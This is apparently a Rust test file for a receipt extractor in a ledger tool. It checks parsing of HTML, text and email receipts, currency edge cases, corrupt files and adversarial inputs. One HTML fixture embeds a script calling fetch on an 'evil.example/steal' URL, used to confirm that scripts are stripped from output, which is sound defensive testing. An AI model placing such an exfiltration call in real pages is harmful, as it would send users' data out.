use std::fs;
use std::path::{Path, PathBuf};
use std::process::Command;
use std::sync::atomic::{AtomicUsize, Ordering};

use tallow_ledger::extract::extract_receipt;
use tallow_ledger::money::{Date, Dec128};

static TMP_COUNTER: AtomicUsize = AtomicUsize::new(0);

struct TempDir(PathBuf);

impl TempDir {
    fn new(label: &str) -> Self {
        let id = TMP_COUNTER.fetch_add(1, Ordering::Relaxed);
        let dir = std::env::temp_dir().join(format!(
            "tallow-ledger-extract-test-{}-{}-{}",
            std::process::id(),
            label,
            id
        ));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).expect("create temp dir");
        Self(dir)
    }

    fn path(&self) -> &Path {
        &self.0
    }
}

impl Drop for TempDir {
    fn drop(&mut self) {
        let _ = fs::remove_dir_all(&self.0);
    }
}

#[test]
fn test_html_receipt_jsonld_and_title_heuristic() {
    let tmp = TempDir::new("html");

    // 1. JSON-LD schema.org Order with merchant, orderDate, totalPrice, priceCurrency.
    let jsonld_path = tmp.path().join("order.html");
    let jsonld_html = r#"<!doctype html>
<html>
<head>
  <title>Ignored Title</title>
  <script type="application/ld+json">
  {
    "@context": "https://schema.org",
    "@type": "Order",
    "merchant": { "@type": "Organization", "name": "Blue Bottle Coffee" },
    "orderDate": "2026-12-15T09:30:00Z",
    "totalPrice": "14.75",
    "priceCurrency": "USD",
    "orderNumber": "ORD-991"
  }
  </script>
  <script>fetch("https://evil.example/steal");</script>
</head>
<body>
  <h1 class="vendor">Blue Bottle Coffee</h1>
  <time datetime="2026-12-15">2026-12-15</time>
  <div class="grand-total">$14.75</div>
</body>
</html>"#;
    fs::write(&jsonld_path, jsonld_html).unwrap();

    let res = extract_receipt(&jsonld_path, "USD");
    assert_eq!(res.vendor.as_deref(), Some("Blue Bottle Coffee"));
    assert_eq!(res.date, Some(Date::parse("2026-12-15").unwrap()));
    let total = res.total.expect("expected total from JSON-LD");
    assert_eq!(total.qty, Dec128::parse("14.75").unwrap());
    assert_eq!(total.commodity, "USD");
    assert!(
        res.confidence_bp >= 8500,
        "expected high confidence for clean JSON-LD order, got {} (reasons: {:?})",
        res.confidence_bp,
        res.reasons
    );
    assert!(
        res.reasons.is_empty(),
        "unexpected reasons: {:?}",
        res.reasons
    );
    assert!(
        !res.snippet.contains("fetch("),
        "script contents must be stripped from snippet: {}",
        res.snippet
    );

    // 2. HTML @graph JSON-LD Invoice with EUR currency and nested totalPaymentDue.
    let invoice_path = tmp.path().join("invoice.html");
    let invoice_html = r#"<!doctype html>
<html>
<head>
  <script type="application/ld+json">
  {
    "@context": "https://schema.org",
    "@graph": [
      {
        "@type": "Invoice",
        "provider": { "@type": "Organization", "name": "Hetzner Online" },
        "paymentDueDate": "2026-11-30",
        "totalPaymentDue": { "price": "19.90", "priceCurrency": "EUR" }
      }
    ]
  }
  </script>
</head>
<body><p>Thank you for your payment.</p></body>
</html>"#;
    fs::write(&invoice_path, invoice_html).unwrap();

    let inv = extract_receipt(&invoice_path, "USD");
    assert_eq!(inv.vendor.as_deref(), Some("Hetzner Online"));
    assert_eq!(inv.date, Some(Date::parse("2026-11-30").unwrap()));
    let inv_total = inv.total.expect("expected total from Invoice JSON-LD");
    assert_eq!(inv_total.qty, Dec128::parse("19.90").unwrap());
    assert_eq!(inv_total.commodity, "EUR");
    assert!(inv.confidence_bp >= 8500);
    assert!(inv.reasons.is_empty());

    // 3. Title fallback + HTML entity decoding + stripped body regex.
    let title_path = tmp.path().join("title.htm");
    let title_html = r#"<!doctype html>
<html>
<head><title>Acme Coffee &amp; Tea - Receipt</title></head>
<body>
  <script>var payload = "do not leak";</script>
  <style>.hidden { display: none; }</style>
  <p>Order Date: 2026-12-03</p>
  <p>Subtotal: $18.00</p>
  <p>Total: $19.99</p>
</body>
</html>"#;
    fs::write(&title_path, title_html).unwrap();

    let tr = extract_receipt(&title_path, "USD");
    assert_eq!(tr.vendor.as_deref(), Some("Acme Coffee & Tea"));
    assert_eq!(tr.date, Some(Date::parse("2026-12-03").unwrap()));
    let tr_total = tr.total.expect("expected total from HTML body");
    assert_eq!(tr_total.qty, Dec128::parse("19.99").unwrap());
    assert_eq!(tr_total.commodity, "USD");
    assert!(
        tr.confidence_bp >= 8500,
        "expected >= 8500 for clean title+date+total, got {} (reasons: {:?})",
        tr.confidence_bp,
        tr.reasons
    );
    assert!(
        tr.reasons.is_empty(),
        "unexpected reasons: {:?}",
        tr.reasons
    );
    assert!(!tr.snippet.contains("do not leak"));
    assert!(!tr.snippet.contains("display: none"));
}

#[test]
fn test_plain_text_receipt_extracts_vendor_date_total() {
    let tmp = TempDir::new("txt");

    let path = tmp.path().join("receipt.txt");
    let text = "\
Whole Foods Market
2026-12-01
Apples          4.50
Bread           5.25
Subtotal:      $9.75
Tax:           $0.75
Total:        $10.50
Thank you for shopping!
";
    fs::write(&path, text).unwrap();

    let res = extract_receipt(&path, "USD");
    assert_eq!(res.vendor.as_deref(), Some("Whole Foods Market"));
    assert_eq!(res.date, Some(Date::parse("2026-12-01").unwrap()));
    let total = res.total.expect("expected total");
    assert_eq!(total.qty, Dec128::parse("10.50").unwrap());
    assert_eq!(total.commodity, "USD");
    assert!(
        res.confidence_bp >= 8500,
        "expected >= 8500, got {} (reasons: {:?})",
        res.confidence_bp,
        res.reasons
    );
    assert!(res.reasons.is_empty());

    // US date format + comma-grouped EUR amount with exact Dec128 precision.
    let eur_path = tmp.path().join("eur.txt");
    let eur_text = "\
Alpine Hardware GmbH
Date: 12/05/2026
Amount Due: EUR 123,456,789,012.34
";
    fs::write(&eur_path, eur_text).unwrap();

    let eur = extract_receipt(&eur_path, "USD");
    assert_eq!(eur.vendor.as_deref(), Some("Alpine Hardware GmbH"));
    assert_eq!(eur.date, Some(Date::parse("2026-12-05").unwrap()));
    let eur_total = eur.total.expect("expected EUR total");
    assert_eq!(eur_total.qty, Dec128::parse("123456789012.34").unwrap());
    assert_eq!(eur_total.commodity, "EUR");
    assert!(eur.confidence_bp >= 8500);
    assert!(eur.reasons.is_empty());

    // Multi-byte UTF-8 lines and "Sub Total:" must never panic or masquerade as final total.
    let utf8_sub_path = tmp.path().join("utf8-sub.txt");
    fs::write(
        &utf8_sub_path,
        "€€€€€ Cafe Müller\n2026-12-06\nSub Total: €9.00\n",
    )
    .unwrap();
    let utf8_sub = extract_receipt(&utf8_sub_path, "USD");
    assert!(
        utf8_sub.total.is_none(),
        "Sub Total must not be treated as final total, got {:?}",
        utf8_sub.total
    );
    assert!(utf8_sub.reasons.iter().any(|r| r.contains("total")));
}

#[test]
fn test_eml_receipt_strips_headers_and_uses_weak_vendor_hint() {
    let tmp = TempDir::new("eml");

    // Body has date + Grand Total, but no standalone merchant line -> weak From: fallback.
    let eml_path = tmp.path().join("receipt.eml");
    let eml = "\
From: \"Roasters Coffee\" <receipts@roasters.example>
To: buyer@example.com
Subject: Your receipt from Roasters
Date: Thu, 10 Dec 2026 08:15:00 +0000
MIME-Version: 1.0

2026-12-10
Item: Espresso Beans
Grand Total: $12.75
";
    fs::write(&eml_path, eml).unwrap();

    let res = extract_receipt(&eml_path, "USD");
    assert_eq!(res.vendor.as_deref(), Some("Roasters Coffee"));
    assert_eq!(res.date, Some(Date::parse("2026-12-10").unwrap()));
    let total = res.total.expect("expected total");
    assert_eq!(total.qty, Dec128::parse("12.75").unwrap());
    assert_eq!(total.commodity, "USD");
    assert!(
        res.confidence_bp < 8000,
        "weak email header vendor should lower confidence below 8000, got {}",
        res.confidence_bp
    );
    assert!(
        res.reasons
            .iter()
            .any(|r| r.contains("header") || r.contains("vendor")),
        "expected reason explaining weak email header vendor, got {:?}",
        res.reasons
    );
    assert!(
        !res.snippet.contains("MIME-Version"),
        "email headers should not appear in snippet: {}",
        res.snippet
    );

    // Body with explicit vendor line succeeds cleanly without header hint penalty.
    let eml_body_vendor = tmp.path().join("receipt-body.eml");
    let eml2 = "\
From: noreply@mailer.example
Subject: Receipt
Date: Thu, 10 Dec 2026 08:15:00 +0000

Roasters Coffee House
2026-12-10
Balance Due: $16.40
";
    fs::write(&eml_body_vendor, eml2).unwrap();

    let res2 = extract_receipt(&eml_body_vendor, "USD");
    assert_eq!(res2.vendor.as_deref(), Some("Roasters Coffee House"));
    assert_eq!(res2.date, Some(Date::parse("2026-12-10").unwrap()));
    assert_eq!(res2.total.unwrap().qty, Dec128::parse("16.40").unwrap());
    assert!(res2.confidence_bp >= 8500);
    assert!(res2.reasons.is_empty());
}

#[test]
fn test_binary_corrupt_file_quarantines_without_panic() {
    let tmp = TempDir::new("binary");

    for (name, bytes) in [
        ("corrupt.txt", &b"\xff\xfe\x00\x01broken receipt"[..]),
        ("corrupt.html", &b"<html>\x00\x80\x81</html>"[..]),
        (
            "random.bin",
            &b"\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR\xff"[..],
        ),
    ] {
        let path = tmp.path().join(name);
        fs::write(&path, bytes).unwrap();

        let res = extract_receipt(&path, "USD");
        assert_eq!(res.confidence_bp, 0, "{name} should have 0 confidence");
        assert!(res.vendor.is_none());
        assert!(res.date.is_none());
        assert!(res.total.is_none());
        assert!(
            res.reasons
                .iter()
                .any(|r| r.contains("binary") || r.contains("non-UTF-8")),
            "{name} expected binary/non-UTF-8 reason, got {:?}",
            res.reasons
        );
    }

    // Oversized file (> 2 MiB) must be rejected without panic or full read.
    let huge = tmp.path().join("huge.txt");
    let data = vec![b'A'; (2 * 1024 * 1024) + 128];
    fs::write(&huge, data).unwrap();

    let huge_res = extract_receipt(&huge, "USD");
    assert_eq!(huge_res.confidence_bp, 0);
    assert!(huge_res.vendor.is_none());
    assert!(huge_res.date.is_none());
    assert!(huge_res.total.is_none());
    assert!(
        huge_res
            .reasons
            .iter()
            .any(|r| r.contains("size") || r.contains("large")),
        "expected size limit reason, got {:?}",
        huge_res.reasons
    );
}

#[test]
fn test_missing_total_produces_quarantine_reason() {
    let tmp = TempDir::new("missing");

    // Missing total
    let no_total = tmp.path().join("no-total.txt");
    fs::write(&no_total, "Corner Bookstore\n2026-12-02\nHardcover Novel\n").unwrap();
    let res = extract_receipt(&no_total, "USD");
    assert_eq!(res.vendor.as_deref(), Some("Corner Bookstore"));
    assert_eq!(res.date, Some(Date::parse("2026-12-02").unwrap()));
    assert!(res.total.is_none());
    assert!(res.confidence_bp < 8000);
    assert!(
        res.reasons.iter().any(|r| r.contains("total")),
        "expected missing total reason, got {:?}",
        res.reasons
    );

    // Missing date
    let no_date = tmp.path().join("no-date.txt");
    fs::write(&no_date, "Corner Bookstore\nTotal: $24.00\n").unwrap();
    let res_nd = extract_receipt(&no_date, "USD");
    assert_eq!(res_nd.vendor.as_deref(), Some("Corner Bookstore"));
    assert!(res_nd.date.is_none());
    assert!(res_nd.total.is_some());
    assert!(res_nd.confidence_bp < 8000);
    assert!(
        res_nd.reasons.iter().any(|r| r.contains("date")),
        "expected missing date reason, got {:?}",
        res_nd.reasons
    );

    // Missing vendor
    let no_vendor = tmp.path().join("no-vendor.txt");
    fs::write(&no_vendor, "2026-12-02\nTotal: $24.00\n").unwrap();
    let res_nv = extract_receipt(&no_vendor, "USD");
    assert!(res_nv.vendor.is_none());
    assert_eq!(res_nv.date, Some(Date::parse("2026-12-02").unwrap()));
    assert!(res_nv.total.is_some());
    assert!(res_nv.confidence_bp < 8000);
    assert!(
        res_nv.reasons.iter().any(|r| r.contains("vendor")),
        "expected missing vendor reason, got {:?}",
        res_nv.reasons
    );
}

#[test]
fn test_pdf_and_image_quarantine_gracefully_without_optional_tools() {
    let tmp = TempDir::new("pdf-img");

    let pdf = tmp.path().join("scan.pdf");
    fs::write(&pdf, b"%PDF-1.4\n%\xe2\xe3\xcf\xd3\n%%EOF\n").unwrap();
    let pdf_res = extract_receipt(&pdf, "USD");
    assert!(
        pdf_res.confidence_bp == 0 || pdf_res.confidence_bp < 8000,
        "unexpected pdf confidence: {}",
        pdf_res.confidence_bp
    );
    assert!(
        pdf_res
            .reasons
            .iter()
            .any(|r| r.contains("pdftotext") || r.contains("no extractable text")),
        "expected explicit pdf reason, got {:?}",
        pdf_res.reasons
    );

    let png = tmp.path().join("photo.png");
    fs::write(&png, b"\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR").unwrap();
    let png_res = extract_receipt(&png, "USD");
    assert!(png_res.confidence_bp == 0 || png_res.confidence_bp < 8000);
    assert!(
        png_res
            .reasons
            .iter()
            .any(|r| r.contains("tesseract") || r.contains("OCR")),
        "expected explicit image OCR reason, got {:?}",
        png_res.reasons
    );
}

#[test]
fn test_tallow_schema_check_passes_when_installed() {
    let tallow_bin = if let Ok(path_var) = std::env::var("PATH") {
        std::env::split_paths(&path_var)
            .map(|d| d.join("tallow"))
            .find(|p| p.is_file())
    } else {
        None
    }
    .or_else(|| {
        std::env::var("HOME")
            .ok()
            .map(|h| PathBuf::from(h).join(".local/bin/tallow"))
            .filter(|p| p.is_file())
    });

    let Some(tallow) = tallow_bin else {
        return;
    };

    let schema = Path::new(env!("CARGO_MANIFEST_DIR"))
        .join("schemas/receipt-generic.extraction.schema.json");
    let out = Command::new(&tallow)
        .args(["schema", "check"])
        .arg(&schema)
        .output()
        .expect("run tallow schema check");
    assert!(
        out.status.success(),
        "tallow schema check failed: stdout={} stderr={}",
        String::from_utf8_lossy(&out.stdout),
        String::from_utf8_lossy(&out.stderr)
    );
}

#[test]
fn test_cli_ingest_uses_extract_receipt() {
    let tmp = TempDir::new("cli-ingest");
    let vault_dir = tmp.path().join("vault");
    let receipt = tmp.path().join("cafe.txt");
    fs::write(&receipt, "Cafe Sunshine\n2026-12-18\nTotal: $7.25\n").unwrap();

    let bin = env!("CARGO_BIN_EXE_tallow-ledger");
    let init = Command::new(bin)
        .args(["init", vault_dir.to_str().unwrap(), "--json"])
        .output()
        .unwrap();
    assert!(init.status.success());

    let ingest = Command::new(bin)
        .args([
            "ingest",
            receipt.to_str().unwrap(),
            "--vault",
            vault_dir.to_str().unwrap(),
            "--json",
        ])
        .output()
        .unwrap();
    assert!(
        ingest.status.success(),
        "stderr: {}",
        String::from_utf8_lossy(&ingest.stderr)
    );
    let stdout = String::from_utf8(ingest.stdout).unwrap();
    assert!(
        stdout.contains("\"status\":\"ready\""),
        "expected clean txt receipt to ingest as ready, got: {stdout}"
    );
}

#[test]
fn test_total_decimal_comma_and_rejects_truncated_candidates() {
    let tmp = TempDir::new("total-edge");

    // EUR 19,90 -> 19.90 EUR
    let eur_prefix = tmp.path().join("eur-prefix.txt");
    fs::write(
        &eur_prefix,
        "Boulangerie Lyon\n2026-12-07\nTotal: EUR 19,90\n",
    )
    .unwrap();
    let res1 = extract_receipt(&eur_prefix, "USD");
    let t1 = res1.total.expect("expected EUR 19,90 total");
    assert_eq!(t1.qty, Dec128::parse("19.90").unwrap());
    assert_eq!(t1.commodity, "EUR");
    assert!(res1.confidence_bp >= 8500);
    assert!(res1.reasons.is_empty());

    // 19,99 EUR -> 19.99 EUR
    let eur_suffix = tmp.path().join("eur-suffix.txt");
    fs::write(&eur_suffix, "Cafe Berlin\n2026-12-08\nTotal: 19,99 EUR\n").unwrap();
    let res2 = extract_receipt(&eur_suffix, "USD");
    let t2 = res2.total.expect("expected 19,99 EUR total");
    assert_eq!(t2.qty, Dec128::parse("19.99").unwrap());
    assert_eq!(t2.commodity, "EUR");
    assert!(res2.confidence_bp >= 8500);
    assert!(res2.reasons.is_empty());

    // Comma-grouped integers must match before 2-digit decimal-comma alternation.
    let usd_grouped = tmp.path().join("usd-grouped.txt");
    fs::write(&usd_grouped, "Hardware Supply\n2026-12-08\nTotal: $1,234\n").unwrap();
    let res3 = extract_receipt(&usd_grouped, "USD");
    let t3 = res3.total.expect("expected $1,234 total");
    assert_eq!(t3.qty, Dec128::parse("1234").unwrap());
    assert_eq!(t3.commodity, "USD");
    assert!(res3.confidence_bp >= 8500);
    assert!(res3.reasons.is_empty());

    let jpy_grouped = tmp.path().join("jpy-grouped.txt");
    fs::write(&jpy_grouped, "Tokyo Inn\n2026-12-08\nTotal: JPY 10,000\n").unwrap();
    let res4 = extract_receipt(&jpy_grouped, "USD");
    let t4 = res4.total.expect("expected JPY 10,000 total");
    assert_eq!(t4.qty, Dec128::parse("10000").unwrap());
    assert_eq!(t4.commodity, "JPY");
    assert!(res4.confidence_bp >= 8500);
    assert!(res4.reasons.is_empty());

    // Ambiguous / truncated candidates must NEVER silently produce a wrong total.
    for (name, body) in [
        (
            "over_scale.txt",
            "Fuel Station\n2026-12-09\nTotal: $14.12345\n",
        ),
        (
            "date_as_total.txt",
            "Acme Corp\n2026-12-09\nTotal: 2026-12-01\n",
        ),
        (
            "eu_grouped.txt",
            "Euro Shop\n2026-12-09\nTotal: 1.234,56 EUR\n",
        ),
        ("percent_total.txt", "Promo Shop\n2026-12-09\nTotal: 50%\n"),
    ] {
        let p = tmp.path().join(name);
        fs::write(&p, body).unwrap();
        let res = extract_receipt(&p, "USD");
        assert!(
            res.total.is_none(),
            "{name} must not truncate into a bogus total, got {:?}",
            res.total
        );
        assert!(
            res.confidence_bp < 8000,
            "{name} must stay below threshold, got {}",
            res.confidence_bp
        );
        assert!(
            res.reasons.iter().any(|r| r.contains("total")),
            "{name} expected missing total reason, got {:?}",
            res.reasons
        );
    }
}

#[test]
fn test_adversarial_unclosed_html_and_long_jsonld_string() {
    let tmp = TempDir::new("perf-safety");

    // Many unclosed `<` tokens must stay O(n) without panic or hang.
    let unclosed_path = tmp.path().join("unclosed.html");
    let mut unclosed =
        String::from("<title>Quick Mart - Receipt</title><p>2026-12-11</p><p>Total: $5.00</p>");
    unclosed.push_str(&"<".repeat(120_000));
    fs::write(&unclosed_path, &unclosed).unwrap();
    let res = extract_receipt(&unclosed_path, "USD");
    assert_eq!(res.vendor.as_deref(), Some("Quick Mart"));
    assert_eq!(res.date, Some(Date::parse("2026-12-11").unwrap()));
    assert_eq!(res.total.unwrap().qty, Dec128::parse("5.00").unwrap());

    // Large `<script>` block must be stripped linearly without leaking into snippet.
    let big_script_path = tmp.path().join("big-script.html");
    let mut big_script = String::from("<html><head><title>Safe Store</title><script>");
    big_script.push_str(&"var x = 1;\n".repeat(15_000));
    big_script.push_str("</script></head><body><p>2026-12-12</p><p>Total: $8.25</p></body></html>");
    fs::write(&big_script_path, &big_script).unwrap();
    let sr = extract_receipt(&big_script_path, "USD");
    assert_eq!(sr.vendor.as_deref(), Some("Safe Store"));
    assert_eq!(sr.total.unwrap().qty, Dec128::parse("8.25").unwrap());
    assert!(!sr.snippet.contains("var x = 1"));

    // Long UTF-8 JSON-LD string must parse cleanly in O(n).
    let long_json_path = tmp.path().join("long-json.html");
    let long_desc = "café ".repeat(20_000);
    let long_html = format!(
        r#"<!doctype html><html><head><script type="application/ld+json">
        {{
          "@context": "https://schema.org",
          "@type": "Order",
          "description": "{long_desc}",
          "merchant": {{ "@type": "Organization", "name": "Nordic Bakery" }},
          "orderDate": "2026-12-14",
          "totalPrice": "21.50",
          "priceCurrency": "EUR"
        }}
        </script></head><body><p>Thanks</p></body></html>"#
    );
    fs::write(&long_json_path, &long_html).unwrap();
    let jr = extract_receipt(&long_json_path, "USD");
    assert_eq!(jr.vendor.as_deref(), Some("Nordic Bakery"));
    assert_eq!(jr.date, Some(Date::parse("2026-12-14").unwrap()));
    let jt = jr.total.expect("expected total from long JSON-LD");
    assert_eq!(jt.qty, Dec128::parse("21.50").unwrap());
    assert_eq!(jt.commodity, "EUR");
    assert!(jr.confidence_bp >= 8500);
    assert!(jr.reasons.is_empty());
}
